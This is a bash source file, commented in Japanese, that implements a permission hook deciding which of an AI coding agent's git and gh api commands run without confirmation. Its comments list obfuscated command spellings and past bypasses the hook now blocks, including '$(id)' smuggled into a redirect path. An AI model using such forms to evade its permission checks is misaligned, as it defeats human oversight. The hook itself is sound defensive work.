# 決まった形でない書き込み・引数が確認なしで通らない形 (add -f・commit --no-verify・push の強制・クォート外の
# 展開や glob 等) か、
# 環境を変えうるセグメント (変数の代入・export 等。分けると持ち越されない) があれば 1。
# push はさらに、許可の一覧に載ったリポへの操作と読めなければ (相対パスの -C・cwd が無い・リモートを確定できない・
# 前で cd や git checkout 等をして行き先が変わりうる) 1。add / commit はどのリポでも通るので見ない。
# push は位置引数の行き先 (`git push <リモート>`) を見るため、_gw_args_ok を通して GW_PUSH_REPO を取る。
# why PRETOOL_MAX_CHARS を超えたら 1: split_segments は 1 文字ずつ回すので、4 万字で bash 5 は 16 秒・bash 3.2 は
#   81 秒かかった (実測)。pretool_decision が同じ上限で解析を止めているのと揃える。
_split_git_writes_permitted() {
  local cmd="$1" seg dir urls u dest=0
  [ "${#cmd}" -le "$PRETOOL_MAX_CHARS" ] || return 1
  _gw_load_allow_list
  while IFS= read -r -d '' seg; do
    if ! _seg_mentions_git_write "$seg"; then
      # サブコマンドの位置の glob (`git p?sh`) は展開後に push になりうるが、行き先を確かめられないので分けさせない
      _seg_has_git_glob_sub "$seg" && return 1
      _gw_changes_vars "$seg" && return 1
      _gw_changes_env "$seg" && dest=1
      continue
    fi
    _gw_parse "$seg" || return 1
    # 分けた後も is_safe_segment で落ちる形 (展開・リダイレクト・glob・空の引数) は、どのリポでも確認に残る
    has_unsafe_metachar "$seg" && return 1
    _seg_misreadable "$seg" 1 1 && return 1
    _gw_args_ok "$GW_OP" ${GW_ARGS[@]+"${GW_ARGS[@]}"} || return 1
    case "$GW_OP" in add|commit) continue ;; esac
    [ "$dest" = 0 ] || return 1
    case "$GW_DIR_ARG" in
      '') dir="$GW_CWD" ;;
      /*) dir="$GW_DIR_ARG" ;;
      *) return 1 ;;
    esac
    [ -n "$dir" ] || return 1
    urls="$(_gw_resolve_urls "$dir" "$GW_OP" "$GW_PUSH_REPO")" || return 1
    [ -n "$urls" ] || return 1
    while IFS= read -r u; do
      [ -n "$u" ] || continue
      _gw_permitted "$(_gw_identity "$u")" "$GW_OP" "$GW_ALLOW_LIST" || return 1
    done <<< "$urls"
  done < <(split_segments "$cmd")
  return 0
}

# 純粋判定: 文字列に git の書き込みが語として現れるか、サブコマンドの位置に glob があるか
# (pretool_decision が gw=1 を立てる条件と同じ)。差し戻してよいかを _split_git_writes_permitted に回すかの判定に使う。
_mentions_git_write_or_glob() {
  local norm
  norm="$(_normalize_for_mention "$1")"
  [[ "$norm" =~ $_GIT_WRITE_MENTION_RE || "$norm" =~ $_GIT_GLOB_SUB_RE ]]
}

# コミットメッセージをヒアドキュメント・コマンド置換 ($( ) / `...`) で渡す git commit。has_unsafe_metachar が
# $( と << を unsafe にするので確認なしでは通らない。中身を読み分ける方式は gh api で 2 度穴が見つかったので取らず、
# 1 回目は deny で差し戻して -F <ファイル> か複数行の -m '...' に出し直させる (pretool_decision が redirect を返し、
# main が同じコマンドの 1 回目だけ deny にする)。
# セグメントの頭の `git [-C <パス>] commit` から、改行・; & | を越えずに置換の始まりまでを見る
_GW_NL=$'\n'
_GW_COMMIT_SUBST_RE='(^|[;&|({'"$_GW_NL"'])[[:space:]]*(git([[:space:]]+-C[[:space:]]+[^[:space:]]+)?[[:space:]]+commit([[:space:]][^;&|'"$_GW_NL"']*)?)(\$\(|`|<<)'
_GW_COMMIT_REDIRECT_MSG="コミットメッセージをヒアドキュメント・コマンド置換 (\$(...)・バッククォート) で渡す git commit は、hook が中身を読めないので確認なしで通せません。メッセージを Write ツールでファイルに書いて \`git commit -F <ファイル>\` で渡すか、複数行の \`-m '...'\` (シングルクォート) で出し直してください。"

# 純粋判定: コマンドに、メッセージをヒアドキュメント・コマンド置換で渡す git commit があり、差し戻せば確認なしで
# 通りうるか。置換より前の引数が _gw_args_ok を通らない commit (--no-verify・-n) は、出し直させても確認が残るので 1
_gw_commit_subst_redirectable() {
  local head saved="$SEG_WHY" i=1 rc=0
  local -a toks=() args=()
  [[ "$1" =~ $_GW_COMMIT_SUBST_RE ]] || return 1
  head="${BASH_REMATCH[2]}"
  # 置換の手前で開いたクォート (-m " の ") を外し、空白で語に割る (read -a はファイル名に展開しない)
  read -r -a toks <<< "$(printf '%s' "$head" | LC_ALL=C tr -d "\"'")"
  if [ "${toks[1]:-}" = '-C' ]; then i=3; fi
  [ "${toks[$i]:-}" = commit ] || return 1
  args=("${toks[@]:$((i+1))}")
  _gw_args_ok commit ${args[@]+"${args[@]}"} || rc=1
  SEG_WHY="$saved"
  return "$rc"
}

# _gw_parse で形と分かったセグメントを、確認なしで通せるか判定する。0: 通す / 1: 通さない (理由は _why)。
# add / commit はどのリポでも通す (送り先が無く、手元のリポの中で閉じる)。リポを見分ける条件 (前段の cd 等・
# -C の絶対パス・cwd・リモートと許可の一覧) は push だけに掛ける。引数の規則と、前段で環境を変えていないことは共通
is_allowed_git_write() {
  local dir urls u n=0 rc=0
  if [ "$GW_VARS_CHANGED" = 1 ]; then
    _why '前のセグメントで変数の代入・export・source など環境を変えうる操作をしていて、git が環境変数から読む設定を確定できない'
    return 1
  fi
  _gw_args_ok "$GW_OP" ${GW_ARGS[@]+"${GW_ARGS[@]}"} || return 1
  case "$GW_OP" in add|commit) return 0 ;; esac
  if [ "$GW_ENV_CHANGED" = 1 ]; then
    _why '前のセグメントで cd・git branch / checkout など行き先を変えうる操作をしていて、どのリポへの push かを確定できない'
    return 1
  fi
  if [ -n "$GW_DIR_ARG" ]; then
    case "$GW_DIR_ARG" in
      /*) dir="$GW_DIR_ARG" ;;
      *) _why 'git -C のパスが絶対パスでない'; return 1 ;;
    esac
  else
    if [ -z "$GW_CWD" ]; then
      _why 'hook の入力に cwd が無く、どのリポへの書き込みかを確定できない'
      return 1
    fi
    dir="$GW_CWD"
  fi
  urls="$(_gw_resolve_urls "$dir" "$GW_OP" "$GW_PUSH_REPO")" || rc=$?
  if [ "$rc" = 3 ]; then
    _why "git push の行き先が登録済みのリモート名でない (${GW_PUSH_REPO})。URL やパスを直接書くと、今いるリポと関係の無い所へも送れる"
    return 1
  fi
  if [ "$rc" != 0 ] || [ -z "$urls" ]; then
    _why "git の ${GW_OP} の行き先のリモートを確定できない ($dir)"
    return 1
  fi
  _gw_load_allow_list
  while IFS= read -r u; do
    [ -n "$u" ] || continue
    n=$((n+1))
    if ! _gw_permitted "$(_gw_identity "$u")" "$GW_OP" "$GW_ALLOW_LIST"; then
      _why "git の ${GW_OP} を確認なしで通す一覧に無いリポ ($u)"
      return 1
    fi
  done <<< "$urls"
  [ "$n" -gt 0 ]
}

# 単一セグメント（trim 済み前提）が safe-prefix に該当するか判定する。
# 0: safe / 1: not safe
is_safe_segment() {
  local seg="$1" gw_mention="${2:-0}"
  SEG_GIT_WRITE=0
  [ -z "$seg" ] && return 1

  # gh api の出力を一時ファイルへ保存する `> /tmp/...` / `>> /tmp/...` は
  # 実運用で多用するため例外的に許可する。リダイレクト先は /tmp/ 配下か
  # Claude Code の scratchpad (/private/tmp/claude-<uid>/...) 配下の
  # リテラルパス（空白・変数展開・.. を含まない）に限定し、リダイレクト部を
  # 剥がして残りを通常判定に回す。それ以外・変数展開ありのリダイレクトは
  # ここでマッチせず、後段の has_unsafe_metachar が > を検出して unsafe にする。
  # why scratchpad も通す: macOS の /tmp は /private/tmp へのリンクなので、既に通している /tmp/ 配下の
  #   一部にすぎない。Claude は一時ファイルを scratchpad に置くよう指示されていて、実パスで書くとこの形になる。
  case "$seg" in
    'gh api '*'>'*)
      # why リダイレクト先の許可文字を制限: 以前は [^[:space:]]+ で任意文字を
      # 受けていたため `> /tmp/$(id).json` のようなコマンド置換がリダイレクト先
      # に紛れ込んでも剥がされて後段の has_unsafe_metachar に届かず ALLOW された
      # (finding #0)。英数字・.・/ ・_・- だけに絞ることで $ ` ( ) 等を構造的に排除する。
      if [[ "$seg" =~ ^(gh\ api\ [^\>]*[^\>[:space:]])[[:space:]]*'>''>'?[[:space:]]*(/tmp/[A-Za-z0-9._/-]+|/private/tmp/claude-[0-9]+/[A-Za-z0-9._/-]+)$ ]] \
         && [[ "${BASH_REMATCH[2]}" != *..* ]]; then
        seg="${BASH_REMATCH[1]}"
      fi
      ;;
  esac

  # クォート外の危険メタ文字（& $ ` ( ) < > 改行）を含むなら不許可。
  if has_unsafe_metachar "$seg"; then
    _why 'クォートの外に & $ ` ( ) < > { や行継続がある (バックグラウンド実行・展開・リダイレクトを判定できない)'
    return 1
  fi

  # escalate-unsafe-bash.sh と同じ危険形チェック (find -exec/-delete・非localhost
  # curl・第三者スキル実行)。これが無いと、escalate 側が ask に格上げした危険形も
  # `gh api` と連結するだけで PermissionRequest 側が allow に戻してしまう (finding #1)。
  # why >/dev/null: has_dangerous_shape は該当時に理由を stdout へ printf する。
  # ここでは真偽だけ使うので、捨てないとフックの JSON 出力に理由文字列が混入する。
  # 理由文は該当したときだけ取り直す (毎回 $(...) で受けるとサブシェルが 1 つ増えるため)。
  if has_dangerous_shape "$seg" >/dev/null; then
    _why "$(has_dangerous_shape "$seg")"
    return 1
  fi

  # 送り先の登録を書き換える git の操作は、safe-prefix に当たっても通さない (_is_git_dest_change)。
  # PreToolUse は pretool_decision が先に ask にするので、ここが効くのは PermissionRequest 側と、
  # 静的 allow に `Bash(git remote *)` のような広い形が戻ったとき。
  if _is_git_dest_change "$seg"; then
    _why 'git の送り先の登録 (リモートの追加・URL の変更・行き先を決める git config) を書き換える'
    return 1
  fi

  # git の add / commit は決まった形なら、push は許可の一覧に載ったリポへの決まった形だけ safe。
  # `git -C <パス> push` も is_safe_git_c より先にここで見る。
  # why git で始まるセグメントだけ: _gw_parse はトークン化でプロセスを 1 つ起動するので、全セグメントに掛けると
  #   長い複合コマンドで遅い。`"git" push` のようにクォートで書いた形はここを通らず、下の語の判定で落ちる。
  #
  # glob は、hook が自分で引数を読んで通す形でだけ見る。gh api・sed・git grep の glob の見方を 2 (フラグに
  # 化けうる glob だけ) にするのは、展開で語が増えても gh api は引数が 1 つでないと実行前に止まり、sed と
  # git grep は読むファイルが増えるだけだから。空の引数は git で始まるセグメントだけで見る。gh api と sed は
  # 空の引数で並びがずれても、hook が値やスクリプトと読んだ語がファイル名や引数として渡るだけで、フラグにはならない。
  # why safe-prefix の形 (静的 allow の写し) は glob を見ない: 静的 allow も展開前の文字列で照合するので、
  #   hook が見ても通る範囲は静的 allow と変わらない。`git log -- src/*.ts` のような読み取りを確認に回さない
  local glob=0
  case "$seg" in
    'git -C '*) glob=1 ;;
    'gh api '*|'sed '*|'git grep'|'git grep '*) glob=2 ;;
  esac
  GW_SUB=''
  local gw_form=1
  case "$seg" in
    git[[:space:]]*)
      if [[ "$seg" =~ $_GIT_GLOB_SUB_RE ]]; then
        _why 'git のサブコマンドの位置に * ? [ があり、bash が展開した後に何のサブコマンドになるかを判定できない'
        return 1
      fi
      if _gw_parse "$seg"; then gw_form=0; glob=1; fi
      if _seg_misreadable "$seg" "$glob" 1; then return 1; fi
      ;;
    *)
      if [ "$glob" != 0 ] && _seg_misreadable "$seg" "$glob" 0; then return 1; fi
      ;;
  esac
  if [ "$gw_form" = 0 ]; then
    is_allowed_git_write || return 1
    SEG_GIT_WRITE=1
    return 0
  fi
  # 書き込みの語が決まった形以外 (`git -c ... push`・`bash -c 'git push'`・`echo git push` など) で
  # 現れるセグメントは、safe-prefix に当たっても通さない。実行されるかを判定しないので確認に倒す。
  # コマンド全体に語が現れるとき (gw_mention=1) だけ見る (正規化は外部コマンドを起動するため)。
  # `git [-C <パス>] <書き込み以外のサブコマンド>` と読めたもの (GW_SUB) は、後ろの判定 (is_safe_git_c 等) に任せる。
  if [ "$gw_mention" = 1 ] && [ -z "$GW_SUB" ] && _seg_mentions_git_write "$seg"; then
    _why 'git の add / commit / push が、決まった形 (git [-C <絶対パス>] <add|commit|push> ...) 以外で現れる'
    return 1
  fi

  # gh api は「読み取りに限られると証明できるとき」だけ safe。静的 allow には
  # Bash(gh api *) が無い前提で、hook が auto-allow の責務を負う。判定は
  # エンドポイントの種類で 2 本に分かれる (is_safe_gh_rest / is_safe_gh_graphql)。
  # どちらもトークンに分割して見る。glob やブロックリスト正規表現では long form
  # (--field/--raw-field) や連結形 (-XDELETE / -Ftitle=x) を取りこぼすため。
  case "$seg" in
    # graphql エンドポイントだけは -f query=... が参照でも必須なので別判定に回す。
    'gh api graphql'|'gh api graphql '*)
      is_safe_gh_graphql "$seg" && return 0
      return 1
      ;;
    'gh api '*)
      is_safe_gh_rest "$seg" && return 0
      return 1
      ;;
    # sed も静的 allow には載せず (glob では読み書きを分けられない)、
    # 行範囲の表示だけと証明できるときに hook が auto-allow する。
    'sed '*)
      is_safe_sed "$seg" && return 0
      _why 'sed は -n と「行番号 + p」のスクリプトだけを読み取りと判定する'
      return 1
      ;;
    # git -C も静的 allow には載せない (パスの位置にワイルドカードを置くと
    # サブコマンド前へのオプション差し込みを排除できないため)。
    'git -C '*)
      is_safe_git_c "$seg" && return 0
      _why 'git -C は「-C <パス> 1 組 + 許可済みサブコマンド」の形だけを判定する'
      return 1
      ;;
    # git grep も静的 allow には載せない (-O が任意コマンドを起動するため)。
    'git grep'|'git grep '*)
      is_safe_git_grep "$seg" && return 0
      _why 'git grep は値を取らない許可済みフラグとパターン・パスだけを判定する'
      return 1
      ;;
  esac

  # それ以外は generated prefix list に対する glob match で判定。
  # `[[ ]]` 内は word-splitting されないので $pattern を unquoted にして OK。
  local pattern
  for pattern in "${SAFE_PREFIXES[@]}"; do
    if [[ "$seg" == $pattern ]]; then
      return 0
    fi
  done

  _why "許可リスト (permissions.allow) に無いコマンド (${seg%%[[:space:]]*})"
  return 1
}

# コマンド全体を分解し、全セグメント safe かつ「hook が責務を負う対象」
# (gh api / git -C / git grep) を 1 つ以上含むときだけ allow。いずれも含まない
# コマンドは静的ルールに委譲する（このフックの役割外）。
#
# 判定の副産物として、理由文の材料を変数に残す (呼び出し側がサブシェルで呼ぶと消える)。
#   EVAL_FAIL_SEG / SEG_WHY: unsafe と判定したセグメントとその理由。gh api のセグメントが
#     落ちていればそれを、無ければ最初に落ちたセグメントを指す。
#     全セグメントが safe なのに対象を含まないときは EVAL_FAIL_SEG が空のまま 1 を返す
#   EVAL_TARGETS: allow の根拠にした対象セグメント (改行区切り)
# $2: コマンド全体に git の add / commit / push が語として現れるか (1 / 0)。省略すると自分で調べる
#   (pretool_decision は正規化済みの文字列で調べてから渡す。正規化は外部コマンドを起動するため)。
evaluate_command() {
  local cmd="$1" gw_mention="${2:-}"
  local has_target=0
  local seg

  EVAL_FAIL_SEG=''
  EVAL_TARGETS=''
  SEG_WHY=''
  GW_ENV_CHANGED=0
  GW_VARS_CHANGED=0
  if [ -z "$gw_mention" ]; then
    gw_mention=0
    _mentions_git_write "$cmd" && gw_mention=1
  fi

  # SAFE_PREFIXES が未設定ならファイルから読む。self-test が事前に
  # 配列を仕込んでいる場合はそれを尊重する。
  if [ -z "${SAFE_PREFIXES+x}" ]; then
    load_safe_prefixes
  fi

  # why 失敗後も gh api のセグメントだけは見る: 理由文が最初に落ちた無関係なセグメント
  # (`python3 a.py; gh api -X DELETE ...` の python3) を指すと、ユーザは gh api 自体が
  # 書き込みだと気づかずに承認しうる。真偽は最初の失敗で確定しているので、以降は理由の差し替えだけ。
  local why_first
  while IFS= read -r -d '' seg; do
    if [ -n "$EVAL_FAIL_SEG" ]; then
      case "$seg" in 'gh api '*) ;; *) continue ;; esac
      why_first="$SEG_WHY"; SEG_WHY=''
      if ! is_safe_segment "$seg" "$gw_mention"; then
        EVAL_FAIL_SEG="$seg"
        break
      fi
      SEG_WHY="$why_first"
      continue
    fi
    if ! is_safe_segment "$seg" "$gw_mention"; then
      EVAL_FAIL_SEG="$seg"
      case "$seg" in 'gh api '*) break ;; esac
      continue
    fi
    # 判定の後に立てる: cd そのものは safe でよく、影響を受けるのは後ろのセグメントの書き込みだけ
    _gw_changes_env "$seg" && GW_ENV_CHANGED=1
    _gw_changes_vars "$seg" && GW_VARS_CHANGED=1
    if [ "$SEG_GIT_WRITE" = 1 ]; then
      has_target=1; EVAL_TARGETS+="${seg}"$'\n'
      continue
    fi
    case "$seg" in
      'gh api '*|'git -C '*|'git grep'|'git grep '*) has_target=1; EVAL_TARGETS+="${seg}"$'\n' ;;
    esac
  done < <(split_segments "$cmd")

  [ -z "$EVAL_FAIL_SEG" ] && [ "$has_target" = 1 ]
}

# gh api / git -C / git grep が語の並びとして現れるか。_normalize_for_mention を通した文字列で見る。
# why gh を [Gg?*][Hh?*] で拾う: macOS の既定の APFS は大小文字を区別しないので `GH api` で gh が起動する
# (実測)。`/opt/homebrew/bin/g? api` のように glob で書いた形も同じ gh になる。
_GH_WORD_RE='[Gg?*][Hh?*]'
_TARGET_MENTION_RE="(^|[^A-Za-z0-9_.-])(${_GH_WORD_RE}[[:space:]]+api|git[[:space:]]+(-C|grep))([^A-Za-z0-9_-]|\$)"
_GH_API_MENTION_RE="(^|[^A-Za-z0-9_.-])${_GH_WORD_RE}[[:space:]]+api([^A-Za-z0-9_-]|\$)"
# PreToolUse で allow の判定 (evaluate_command) に掛けるコマンドの最大文字数。pretool_decision 参照。
# why bash 3.2 だけ小さく: 1 文字ずつ取り出す処理が bash 3.2 では長さの 2 乗で遅くなり、
# 7900 字で 32 秒かかった (bash 5.3 は 1 秒)。2000 字なら 1.2 秒で、allow になる gh api の実ログ最長
# 1160 字も収まる。hook は PATH 上の bash で動くので、どちらの版で起動されても待たせないようにする
if [ "${BASH_VERSINFO[0]}" -ge 4 ]; then
  PRETOOL_MAX_CHARS="${PRETOOL_MAX_CHARS:-8000}"
else
  PRETOOL_MAX_CHARS="${PRETOOL_MAX_CHARS:-2000}"
fi

# 純粋変換: 「gh api が現れるか」の検出用に、bash が語を組み立て直す記号を消す。
# why: bash は `"gh" api` / `g\h api` / `{gh,} api` / `gh {api,}` / `gh${IFS}api` / `/bin/g[h] api` /
# `$(which gh) api` / `gh \<改行>api` を gh api として実行する。クォート・エスケープ・ブレース・
# 角括弧・括弧・カンマ・`$` を消し、`${IFS}` と行継続を空白に置き換えれば同じ語の並びが現れる。
# 消しすぎて無関係な語が繋がっても、gh api の言及ありと判定されて ask 側に倒れるだけ。
# 限界: `$'\x67h' api` のように文字コードで書いた形は現れない。
# 記号を消すだけだと `system("gh api")` が `systemgh api` に繋がって語境界を失うので、
# 記号を空白に置き換えた版も並べて出す (呼び出し側はどちらかに一致すれば言及ありとみなす)。
# why sed / tr: bash 3.2 (macOS の /bin/bash) の ${s//pat/rep} は長い文字列や日本語を含む文字列で
# 極端に遅く、17000 字のコマンド 1 件で 2 分を超えた。全 Bash 呼び出しで走るので外部コマンドに任せる。
# 行末の `\` (行継続) は改行の手前で空白に置き換える (改行自体は空白として正規表現に一致する)。
# 下の 3 関数はどれも行数を変えない (_gh_api_mention_lines が元の行と突き合わせるため)。
_mention_base() {
  printf '%s' "$1" | LC_ALL=C sed -e 's/\\$/ /' -e 's/\${IFS}/ /g' -e 's/\$IFS/ /g' | LC_ALL=C tr -d '\\'
}
_MENTION_SYMBOLS="'\"\`{}[],\$()"
_mention_drop()  { LC_ALL=C tr -d "$_MENTION_SYMBOLS"; }
_mention_space() { LC_ALL=C tr "$_MENTION_SYMBOLS" '            '; }
_normalize_for_mention() {
  local s
  s="$(_mention_base "$1")"
  printf '%s' "$s" | _mention_drop
  printf '\n'
  printf '%s' "$s" | _mention_space
}

# 正規化が消す・置き換える文字 (_MENTION_SYMBOLS とバックスラッシュ) のどれかを含むか。
# _MENTION_SYMBOLS を変えたらここも変える (self-test が 1 文字ずつ突き合わせる)。
_MENTION_SYM_RE="[][\\\\'\"\`{},\$()]"

# 純粋判定: セグメントに git の add / commit / push が語として現れるか (_mentions_git_write と同じ判定)。
# why 先に生のまま見る: 正規化は外部コマンドを起動するので、全セグメントに掛けると長い複合コマンドで遅い
#   (bash 5 で 2700 字・280 セグメントの判定に 3.5 秒)。正規化が変えるのは _MENTION_SYM_RE の文字の周りだけ
#   なので、それを含まないセグメントは生の文字列で判定が決まる。
_seg_mentions_git_write() {
  [[ "$1" =~ $_GIT_WRITE_MENTION_RE ]] && return 0
  [[ "$1" =~ $_MENTION_SYM_RE ]] || return 1
  _mentions_git_write "$1"
}

# 純粋判定: セグメントの git のサブコマンドの位置に glob があるか (_GIT_GLOB_SUB_RE。_seg_mentions_git_write と同じく
# 正規化が要るときだけ正規化する)。
_seg_has_git_glob_sub() {
  [[ "$1" =~ $_GIT_GLOB_SUB_RE ]] && return 0
  [[ "$1" =~ $_MENTION_SYM_RE ]] || return 1
  [[ "$(_normalize_for_mention "$1")" =~ $_GIT_GLOB_SUB_RE ]]
}

# 純粋判定: PreToolUse としての判定を allow / ask / pass の 1 語で出力する。
# why PreToolUse でも判定する: PermissionRequest の allow は、確認ダイアログと並行して走る
# hook の結果として届く。cmux の feed hook のように応答を待つ PermissionRequest hook が
# 同居すると、Claude Code は全 hook の結果が揃うまで決定を受け取れず、先にダイアログで
# 決着してしまう。PreToolUse の allow は確認の手前で効くので、その競合が起きない。
# why gh api が現れたら allow 以外は ask: 静的 ask の `Bash(gh api *)` は PreToolUse の allow より
# 強く、残すと読み取りも確認に落ちる。外した代わりに書き込みの確認をここが担う。
# 「実行しない形 (heredoc の本文・コメント・grep のパターン)」を見分けて素通しする方式は、
# bash の構文 (heredoc・コメント・行をまたぐクォート) の読み違いがそのまま書き込みの素通りに
# なった (コードレビューで実測)。読み違えても ask 側に倒れるよう、語として現れたら確認に回す。
# git の add / commit / push も同じ扱い: 静的 ask を外した代わりに、決まった形の add / commit と、許可の一覧に
# 載ったリポへの決まった形の push だけ allow、それ以外で語として現れたら ask (`git -C <パス> push` も `jj git push` も)。
# メッセージをヒアドキュメント・コマンド置換で渡す commit は redirect (main が 1 回目だけ deny で差し戻す)。
# gh api の書き込みは lib/gh-write-policy.sh で分ける。署名付きのコメント・下書きのレビュー等の決まった形は
# allow、署名なしは deny、本文を hook が読めない形は redirect (main が 1 回目だけ deny で差し戻す)。
# 1 行目が判定 (allow / ask / deny / redirect / pass)、pass 以外は 2 行目以降が理由文。
pretool_decision() {
  local cmd="$1" norm too_long=0 gw=0
  norm="$(_normalize_for_mention "$cmd")"
  # 送り先の登録の書き換えは、どの形でも allow にしない (_is_git_dest_change)
  if _is_git_dest_change "$norm"; then
    echo ask
    _git_dest_ask_reason "$norm"
    return
  fi
  [[ "$norm" =~ $_GIT_WRITE_MENTION_RE ]] && gw=1
  [[ "$norm" =~ $_GIT_GLOB_SUB_RE ]] && gw=1
  # 全 Bash 呼び出しで起動するので、対象の語が無ければトークン化せずに抜ける
  [[ "$gw" = 1 || "$norm" =~ $_TARGET_MENTION_RE ]] || { echo pass; return; }
  # evaluate_command は 1 文字ずつ回すので長さに対して急に遅くなる (8000 字で約 1 秒、
  # 25000 字で 6〜15 秒)。allow になる gh api は実ログで最長 1160 字なので、上限を超えたら解析しない
  if [ "${#cmd}" -gt "$PRETOOL_MAX_CHARS" ]; then
    too_long=1
  elif evaluate_command "$cmd" "$gw"; then
    echo allow
    _allow_reason
    return
  fi
  if [[ "$norm" =~ $_GH_API_MENTION_RE ]]; then
    # 書き込みは lib/gh-write-policy.sh で分ける (署名付きのコメント・下書きのレビュー等は allow、
    # 署名なしは deny、本文を読めない形は redirect)。対象外 (none) と長すぎる形は従来どおり ask
    if [ "$too_long" = 0 ]; then
      ghp_api_decide "$cmd" "$GW_CWD"
      case "$GHP_DECISION" in
        allow|deny|redirect)
          echo "$GHP_DECISION"
          printf '%s' "$GHP_REASON"
          return
          ;;
        ask)
          echo ask
          _ask_reason "$cmd" 0 "$GHP_REASON"
          return
          ;;
      esac
    fi
    echo ask
    _ask_reason "$cmd" "$too_long"
    return
  fi
  if [ "$gw" = 1 ]; then
    # メッセージをヒアドキュメント・コマンド置換で渡す commit は、1 回目だけ差し戻して -F <ファイル> 等に出し直させる。
    # 最初に落ちたセグメントがその commit のときに限る。前のセグメントが別の理由で落ちていれば、出し直しても確認が残る
    local redirect_target="$cmd"
    [ "$too_long" = 1 ] || redirect_target="${EVAL_FAIL_SEG:-}"
    if [ -n "$redirect_target" ] && _gw_commit_subst_redirectable "$redirect_target"; then
      echo redirect
      printf '%s' "$_GW_COMMIT_REDIRECT_MSG"
      return
    fi
    echo ask
    _git_write_ask_reason "$cmd" "$too_long"
    return
  fi
  echo pass
}

# 純粋変換: 理由文に載せるため、長い文字列を切り詰めて 1 行にする。
# 切り詰めを先に行うのは、bash 3.2 の ${s//…} が長い文字列で極端に遅いため (_normalize_for_mention 参照)。
_clip() {
  local s="$1" n="$2"
  [ "${#s}" -le "$n" ] || s="${s:0:$n}…"
  printf '%s' "${s//$'\n'/ ⏎ }"
}

# 純粋変換: gh api が現れる行を元の表記のまま出す (前後の空白を落とし、長い行は切り詰める)。
# why 行単位: 確認ダイアログには長いコマンドの全体が出ても、heredoc やコメントの中のどこに
# gh api があるのかは読み取りにくい。正規化した文字列ではなく元の行を出すのは、ユーザが
# ダイアログのコマンドと突き合わせられるようにするため。
# 行継続 (`gh \<改行>api`) のように行をまたぐ形は行単位では見つからず、何も出さない。
_GH_API_MENTION_MAX_LINES=5
# why 全体を 1 回だけ正規化して元の行と並べて読む: 行ごとに正規化するとプロセス起動が行数分かかり、
# api を含む行が 200 行ある heredoc で確認ダイアログが 1.7 秒遅れた。素の行に api を含むかで先に
# 絞る方式は `gh a\pi` / `gh "a"pi` を取りこぼす。正規化は行数を変えないので行番号で対応が取れる。
# 複数行のコマンドでは行末に行番号を添える (ダイアログのコマンド全文と突き合わせやすくする)。
_gh_api_mention_lines() {
  local line a b base n=0 more=0 ln=0 multi=0
  base="$(_mention_base "$1")"
  [[ "$1" == *$'\n'* ]] && multi=1
  while IFS= read -r line <&3 && IFS= read -r a <&4 && IFS= read -r b <&5; do
    ln=$((ln+1))
    [[ "$a" =~ $_GH_API_MENTION_RE || "$b" =~ $_GH_API_MENTION_RE ]] || continue
    if [ "$n" -ge "$_GH_API_MENTION_MAX_LINES" ]; then
      more=$((more+1)); continue
    fi
    if [ "$multi" = 1 ]; then
      printf '  %s  (%d 行目)\n' "$(_clip "$(trim "$line")" 120)" "$ln"
    else
      printf '  %s\n' "$(_clip "$(trim "$line")" 120)"
    fi
    n=$((n+1))
  done 3< <(printf '%s\n' "$1") \
       4< <(printf '%s\n' "$base" | _mention_drop) \
       5< <(printf '%s\n' "$base" | _mention_space)
  [ "$more" = 0 ] || printf '  (ほか %d 行)\n' "$more"
}

# ask の理由文。evaluate_command が残した EVAL_FAIL_SEG / SEG_WHY を読む (同じシェルで呼ぶこと)。
# why 理由を分ける: 確認ダイアログでユーザが「何を、なぜ確認させられているのか」を判断できるように
# する。書き込みなら承認、読み取りなのに落ちたなら hook の判定漏れとして直す、の分かれ目になる。
_ask_reason() {
  local cmd="$1" too_long="$2" policy="${3:-}" lines
  printf '%s\n' 'gh api の書き込み、または読み取りに限ると判定できない gh api の呼び出しです'
  if [ -n "$policy" ]; then
    # lib/gh-write-policy.sh が書き込みとして読めたうえで確認にした理由
    printf '理由: %s\n' "$policy"
  elif [ "$too_long" = 1 ]; then
    printf '理由: コマンドが %d 字あり、判定する長さの上限 (%d 字) を超えたため、読み取りかどうかを判定していません\n' \
      "${#cmd}" "$PRETOOL_MAX_CHARS"
  elif [ -z "$EVAL_FAIL_SEG" ]; then
    printf '%s\n' '理由: gh api がコマンドの先頭以外 (別コマンドの引数・文字列・heredoc の本文など) に現れていて、実行されるかを判定していません'
  else
    printf '理由: `%s` — %s\n' "$(_clip "$EVAL_FAIL_SEG" 100)" "${SEG_WHY:-読み取りと判定できない}"
  fi
  lines="$(_gh_api_mention_lines "$cmd")"
  if [ -n "$lines" ]; then
    printf '該当箇所:\n%s' "$lines"
  else
    printf '%s' '該当箇所: 行をまたぐ形などで、gh api の現れる行を特定できませんでした'
  fi
}

# git の書き込みで確認に回したときの理由文。_ask_reason と同じく EVAL_FAIL_SEG / SEG_WHY を読む。
_git_write_ask_reason() {
  local cmd="$1" too_long="$2"
  printf '%s\n' 'git の add / commit / push のうち、確認なしで通す条件 (add / commit は決まった形、push は許可の一覧に載ったリポへの決まった形) を満たさないものです'
  if [ "$too_long" = 1 ]; then
    printf '理由: コマンドが %d 字あり、判定する長さの上限 (%d 字) を超えたため、判定していません' \
      "${#cmd}" "$PRETOOL_MAX_CHARS"
  elif [ -z "$EVAL_FAIL_SEG" ]; then
    printf '%s' '理由: git の書き込みがコマンドの先頭以外 (別コマンドの引数・文字列・heredoc の本文など) に現れていて、実行されるかを判定していません'
  else
    printf '理由: `%s` — %s' "$(_clip "$EVAL_FAIL_SEG" 100)" "${SEG_WHY:-確認なしで通せると判定できない}"
  fi
}

# 送り先の登録の書き換えで確認に回したときの理由文。$1 は正規化済みのコマンド。
_git_dest_ask_reason() {
  printf '%s\n' 'git の送り先の登録 (リモートの追加・URL の変更・行き先を決める git config) を書き換える操作です'
  printf '%s' '理由: 登録したリモートへの push は、その URL が許可の一覧に載っていれば確認なしで通るため、登録の書き換えそのものを確認します (git config はキーを読むだけでも確認になります。行き先は git remote -v で確認なしに読めます)'
  # gh api の書き込みを同じコマンドに混ぜても、理由文が送り先の話だけになって見落とされないように添える
  if [[ "$1" =~ $_GH_API_MENTION_RE ]]; then
    printf '\n%s' 'このコマンドには gh api も含まれています'
  fi
}

# allow の理由文。PreToolUse の allow の理由は debug ログにしか出ないので、
# 後から「何を通したか」を追える最小限に留める。
_allow_reason() {
  local seg out=''
  while IFS= read -r seg; do
    [ -n "$seg" ] || continue
    out+="${out:+ / }$(_clip "$seg" 80)"
  done <<< "$EVAL_TARGETS"
